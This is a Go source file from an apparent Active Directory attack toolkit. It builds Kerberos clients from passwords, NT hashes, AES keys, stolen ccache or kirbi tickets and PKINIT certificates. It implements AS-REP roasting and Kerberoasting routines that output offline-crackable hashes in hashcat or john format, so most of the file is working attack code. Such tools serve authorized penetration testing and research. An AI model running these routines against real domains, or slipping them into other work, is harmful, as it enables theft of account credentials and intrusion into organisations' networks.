package kerberos

import (
	"fmt"
	"os"
	"strings"
	"time"

	"github.com/Ganron007/AD-IOE/internal/core/fsutil"

	mkerberos "github.com/TheManticoreProject/Manticore/network/kerberos/v5"
	"github.com/TheManticoreProject/Manticore/network/kerberos/v5/attacks"
)

// ClientOptions configures a Kerberos client built from CLI auth material.
type ClientOptions struct {
	Username   string
	Realm      string
	KDC        string
	Password   string
	NTHashHex  string
	AESKeyHex  string
	KeytabPath string
	CCachePath string
	KirbiPath  string
	PreferRC4  bool
	// PKINIT enables certificate-based pre-authentication with the configured
	// certificate/key pair and KDC trust policy (same semantics as PKINITOptions).
	PKINITCertPath    string
	PKINITKeyPath     string
	PKINITKDCCertPath string
	PKINITAnchorPaths []string
	PKINITInsecure    bool
	// RealmKDCs maps cross-realm target realms to explicit KDC hosts.
	RealmKDCs map[string]string
	// KDCResolver, when set, resolves a realm to a KDC host during cross-realm
	// referral chasing (WithKDCResolver). Packs wire this to their pinned policy
	// resolver so unknown realms cannot trigger unpinned DNS SRV lookups.
	KDCResolver func(realm string) (string, error)
	// FAST enables Kerberos armoring. FASTArmorCCache optionally selects a
	// separate TGT as armor; otherwise the client's own credential material is
	// used to obtain the armor TGT first.
	FAST            bool
	FASTArmorCCache string
	// Postdate requests a postdated TGT starting at this time.
	Postdate time.Time
	// NoPAC requests service tickets without a PAC (GetTGS includePAC=false).
	NoPAC bool
}

// BuildClient builds a configured Kerberos client. Manticore types remain
// inside the adapters layer; callers outside adapters must not use this.
func BuildClient(opts ClientOptions) (*mkerberos.KerberosClient, error) {
	return buildClient(opts)
}

// PinnedKDCResolver returns a WithKDCResolver callback limited to the pinned
// home KDC and explicit --realm-kdc mappings. Unknown realms return an error
// instead of falling back to unpinned DNS SRV discovery.
func PinnedKDCResolver(homeRealm, homeKDC string, realmKDCs map[string]string) func(realm string) (string, error) {
	normalized := make(map[string]string, len(realmKDCs))
	for realm, host := range realmKDCs {
		r := strings.ToUpper(strings.TrimSpace(realm))
		h := strings.TrimSpace(host)
		if r != "" && h != "" {
			normalized[r] = h
		}
	}
	homeRealm = strings.ToUpper(strings.TrimSpace(homeRealm))
	homeKDC = strings.TrimSpace(homeKDC)
	return func(realm string) (string, error) {
		r := strings.ToUpper(strings.TrimSpace(realm))
		if r == "" {
			return "", fmt.Errorf("kerberos: empty realm")
		}
		if host := normalized[r]; host != "" {
			return host, nil
		}
		if r == homeRealm && homeKDC != "" {
			return homeKDC, nil
		}
		return "", fmt.Errorf("kerberos: realm %q has no pinned KDC; supply --realm-kdc %s=<host>", r, r)
	}
}

func credentialSources(opts ClientOptions) ([]string, error) {
	var sources []string
	add := func(name, value string) {
		if strings.TrimSpace(value) != "" {
			sources = append(sources, name)
		}
	}
	add("keytab", opts.KeytabPath)
	add("password", opts.Password)
	add("NT hash", opts.NTHashHex)
	add("AES key", opts.AESKeyHex)
	add("ccache", opts.CCachePath)
	add("kirbi", opts.KirbiPath)
	hasCert := strings.TrimSpace(opts.PKINITCertPath) != ""
	hasKey := strings.TrimSpace(opts.PKINITKeyPath) != ""
	if hasCert != hasKey {
		return nil, fmt.Errorf("kerberos: PKINIT requires both a certificate and a private key")
	}
	if hasCert {
		sources = append(sources, "PKINIT certificate")
	}
	return sources, nil
}

func buildClient(opts ClientOptions) (*mkerberos.KerberosClient, error) {
	username := strings.TrimSpace(opts.Username)
	realm := strings.ToUpper(strings.TrimSpace(opts.Realm))
	kdc := strings.TrimSpace(opts.KDC)
	if kdc == "" {
		return nil, fmt.Errorf("kerberos: KDC is required")
	}
	sources, err := credentialSources(opts)
	if err != nil {
		return nil, err
	}
	if len(sources) > 1 {
		return nil, fmt.Errorf("kerberos: conflicting credential material supplied (%s); choose exactly one", strings.Join(sources, ", "))
	}
	ticketOnly := len(sources) == 1 && (sources[0] == "ccache" || sources[0] == "kirbi")
	envFallback := len(sources) == 0 && strings.TrimSpace(os.Getenv("KRB5CCNAME")) != ""
	if !ticketOnly && !envFallback && (username == "" || realm == "") {
		return nil, fmt.Errorf("kerberos: username, realm and KDC are required")
	}

	kc := mkerberos.NewClient(username, realm, kdc)
	configured := false
	switch {
	case len(sources) == 0 && envFallback:
		if err := kc.LoadTGTFromCCacheEnv(); err != nil {
			return nil, fmt.Errorf("kerberos: KRB5CCNAME ccache: %w", err)
		}
		configured = true
	case strings.TrimSpace(opts.KeytabPath) != "":
		if err := kc.WithKeytabFile(opts.KeytabPath); err != nil {
			return nil, fmt.Errorf("kerberos: keytab: %w", err)
		}
		configured = true
	case strings.TrimSpace(opts.Password) != "":
		kc.WithPassword(opts.Password)
		configured = true
	case strings.TrimSpace(opts.NTHashHex) != "":
		if err := kc.WithNTHash(opts.NTHashHex); err != nil {
			return nil, fmt.Errorf("kerberos: NT hash: %w", err)
		}
		configured = true
	case strings.TrimSpace(opts.AESKeyHex) != "":
		if err := kc.WithAESKey(opts.AESKeyHex); err != nil {
			return nil, fmt.Errorf("kerberos: AES key: %w", err)
		}
		configured = true
	case strings.TrimSpace(opts.CCachePath) != "":
		if err := kc.LoadTGTFromCCacheFile(opts.CCachePath); err != nil {
			return nil, fmt.Errorf("kerberos: ccache: %w", err)
		}
		configured = true
	case strings.TrimSpace(opts.KirbiPath) != "":
		if err := kc.LoadTGTFromKirbiFile(opts.KirbiPath); err != nil {
			return nil, fmt.Errorf("kerberos: kirbi: %w", err)
		}
		configured = true
	case strings.TrimSpace(opts.PKINITCertPath) != "" && strings.TrimSpace(opts.PKINITKeyPath) != "":
		certDER, key, cerr := loadCertAndKey(opts.PKINITCertPath, opts.PKINITKeyPath)
		if cerr != nil {
			return nil, cerr
		}
		kc.WithPKINIT(key, certDER)
		if terr := configurePKINITTrust(kc, PKINITOptions{
			KDCCertPath: opts.PKINITKDCCertPath, KDCAnchorPaths: opts.PKINITAnchorPaths,
			InsecureSkipKDCVerification: opts.PKINITInsecure,
		}); terr != nil {
			return nil, terr
		}
		configured = true
	}
	if !configured {
		return nil, fmt.Errorf("kerberos: no credential material supplied (password, hash, AES key, keytab, ccache, kirbi, PKINIT or KRB5CCNAME)")
	}
	for r, host := range opts.RealmKDCs {
		rr := strings.ToUpper(strings.TrimSpace(r))
		hh := strings.TrimSpace(host)
		if rr == "" || hh == "" {
			return nil, fmt.Errorf("kerberos: invalid realm KDC mapping %q=%q", r, host)
		}
		kc.WithRealmKDC(rr, hh)
	}
	if opts.KDCResolver != nil {
		kc.WithKDCResolver(opts.KDCResolver)
	}
	if opts.PreferRC4 {
		kc.PreferRC4ServiceTicket()
	}
	if !opts.Postdate.IsZero() {
		kc.WithPostdate(opts.Postdate)
	}
	if opts.FAST {
		armorOpts := ClientOptions{
			Username: username, Realm: realm, KDC: kdc,
			Password: opts.Password, NTHashHex: opts.NTHashHex, AESKeyHex: opts.AESKeyHex,
			KeytabPath: opts.KeytabPath, CCachePath: opts.CCachePath, KirbiPath: opts.KirbiPath,
			PKINITCertPath: opts.PKINITCertPath, PKINITKeyPath: opts.PKINITKeyPath,
			PKINITKDCCertPath: opts.PKINITKDCCertPath, PKINITAnchorPaths: opts.PKINITAnchorPaths,
			PKINITInsecure: opts.PKINITInsecure, RealmKDCs: opts.RealmKDCs, KDCResolver: opts.KDCResolver,
		}
		if strings.TrimSpace(opts.FASTArmorCCache) != "" {
			armorOpts = ClientOptions{Username: username, Realm: realm, KDC: kdc, CCachePath: opts.FASTArmorCCache}
		}
		armor, err := buildClient(armorOpts)
		if err != nil {
			return nil, fmt.Errorf("kerberos: FAST armor client: %w", err)
		}
		if err := ensureTGT(armor); err != nil {
			return nil, fmt.Errorf("kerberos: FAST armor TGT: %w", err)
		}
		kc.WithFASTArmorFromClient(armor)
	}
	return kc, nil
}

func ensureTGT(kc *mkerberos.KerberosClient) error {
	if kc.HasTGT() {
		return nil
	}
	if err := kc.GetTGT(); err != nil {
		return fmt.Errorf("kerberos: get TGT: %w", err)
	}
	return nil
}

// GetTGT requests a TGT and optionally saves it as a ccache file.
func GetTGT(opts ClientOptions, outCCache string) (string, error) {
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := kc.GetTGT(); err != nil {
		return "", fmt.Errorf("kerberos: get TGT: %w", err)
	}
	if strings.TrimSpace(outCCache) != "" {
		cc, err := kc.ExportTGTCCache()
		if err != nil {
			return "", fmt.Errorf("kerberos: export TGT ccache: %w", err)
		}
		blob, err := cc.Marshal()
		if err != nil {
			return "", fmt.Errorf("kerberos: encode TGT ccache: %w", err)
		}
		if err := fsutil.WriteFileAtomic0600(outCCache, blob); err != nil {
			return "", fmt.Errorf("kerberos: save TGT ccache: %w", err)
		}
	}
	return fmt.Sprintf("TGT obtained for %s@%s", opts.Username, strings.ToUpper(opts.Realm)), nil
}

// GetST requests a service ticket for spn and optionally saves it as a ccache.
func GetST(opts ClientOptions, spn, outCCache string) (string, error) {
	if strings.TrimSpace(spn) == "" {
		return "", fmt.Errorf("kerberos: SPN is required")
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	if _, _, _, _, err := kc.GetTGS(spn, !opts.NoPAC); err != nil {
		return "", fmt.Errorf("kerberos: get TGS: %w", err)
	}
	if strings.TrimSpace(outCCache) != "" {
		blob, err := kc.ExportServiceTicketCCache(spn)
		if err != nil {
			return "", fmt.Errorf("kerberos: save service ticket ccache: %w", err)
		}
		if err := fsutil.WriteFileAtomic0600(outCCache, blob); err != nil {
			return "", fmt.Errorf("kerberos: save service ticket ccache: %w", err)
		}
	}
	return fmt.Sprintf("service ticket obtained for %s", spn), nil
}

// ASREPRoast performs an unauthenticated AS-REQ for username and returns a
// crackable hash in hashcat or john format.
func ASREPRoast(username, realm, kdc, format string) (string, error) {
	if strings.TrimSpace(username) == "" || strings.TrimSpace(realm) == "" || strings.TrimSpace(kdc) == "" {
		return "", fmt.Errorf("kerberos: username, realm and KDC are required")
	}
	res, err := mkerberos.ASREPRoast(username, strings.ToUpper(strings.TrimSpace(realm)), strings.TrimSpace(kdc))
	if err != nil {
		return "", fmt.Errorf("kerberos: AS-REP roast: %w", err)
	}
	switch strings.ToLower(strings.TrimSpace(format)) {
	case "", "hashcat":
		return attacks.FormatASREPHashWithSalt(res.Username, res.Realm, res.Salt, res.EncryptionType, res.CipherText)
	case "john":
		return attacks.FormatASREPHashJohnWithSalt(res.Username, res.Realm, res.Salt, res.EncryptionType, res.CipherText)
	default:
		return "", fmt.Errorf("kerberos: invalid hash format %q (valid: hashcat, john)", format)
	}
}

// Kerberoast obtains a TGT and requests a service ticket for spn, returning a
// crackable hash in hashcat or john format.
func Kerberoast(opts ClientOptions, spn, format string) (string, error) {
	if strings.TrimSpace(spn) == "" {
		return "", fmt.Errorf("kerberos: SPN is required")
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	res, err := kc.Kerberoast(spn)
	if err != nil {
		return "", fmt.Errorf("kerberos: Kerberoast: %w", err)
	}
	realm := strings.ToUpper(strings.TrimSpace(opts.Realm))
	switch strings.ToLower(strings.TrimSpace(format)) {
	case "", "hashcat":
		return attacks.FormatTGSHash(opts.Username, realm, res.SPN, res.EType, res.Cipher)
	case "john":
		return attacks.FormatTGSHashJohn(opts.Username, realm, res.SPN, res.EType, res.Cipher)
	default:
		return "", fmt.Errorf("kerberos: invalid hash format %q (valid: hashcat, john)", format)
	}
}
